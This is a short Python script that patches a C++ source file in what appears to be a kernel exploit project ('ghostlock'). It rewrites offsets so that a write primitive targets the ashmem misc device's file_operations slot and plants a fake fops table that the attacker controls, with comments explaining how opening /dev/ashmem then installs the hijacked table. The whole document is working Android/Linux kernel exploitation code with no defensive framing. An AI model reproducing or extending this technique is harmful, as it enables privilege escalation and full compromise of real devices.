p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()

old = """            const uint64_t clean_lock = clean_alias(0x03d2e808ULL);
            const uint64_t clean_target = clean_lock + 8ULL;"""
new = """            /* Point the root store at the ashmem miscdevice's fops slot: the
             * value planted there is R = fake_fops (a page we control), which is
             * exactly step L2b of the reference flow -- afterwards
             * open("/dev/ashmem") installs our table as file->f_op.  The lock
             * window sits 8 bytes before the slot so root->rb_node == the slot. */
            const uint64_t clean_lock =
                    clean_alias(static_cast<uint64_t>(
                                        ::ghostlock::kernel::ASHMEM_MISC_FOPS_OFF) - 8ULL);
            const uint64_t clean_target = clean_lock + 8ULL;"""
assert old in s
s = s.replace(old, new, 1)

old2 = """            const uint64_t clean_value = clean_alias(0x03d2e908ULL);"""
new2 = """            /* R doubles as "the value we plant" and "the node the re-enqueue
             * walks": it must be writable, its first qword becomes 1 (black),
             * its children must be zero.  fake_fops satisfies all three. */
            const uint64_t clean_value =
                    static_cast<uint64_t>(session::g_exploit_session.heap.current.fake_fops);"""
assert old2 in s
s = s.replace(old2, new2, 1)

open(p, 'w', encoding='utf-8', newline='').write(s)
print("clean shape -> ashmem fops slot")
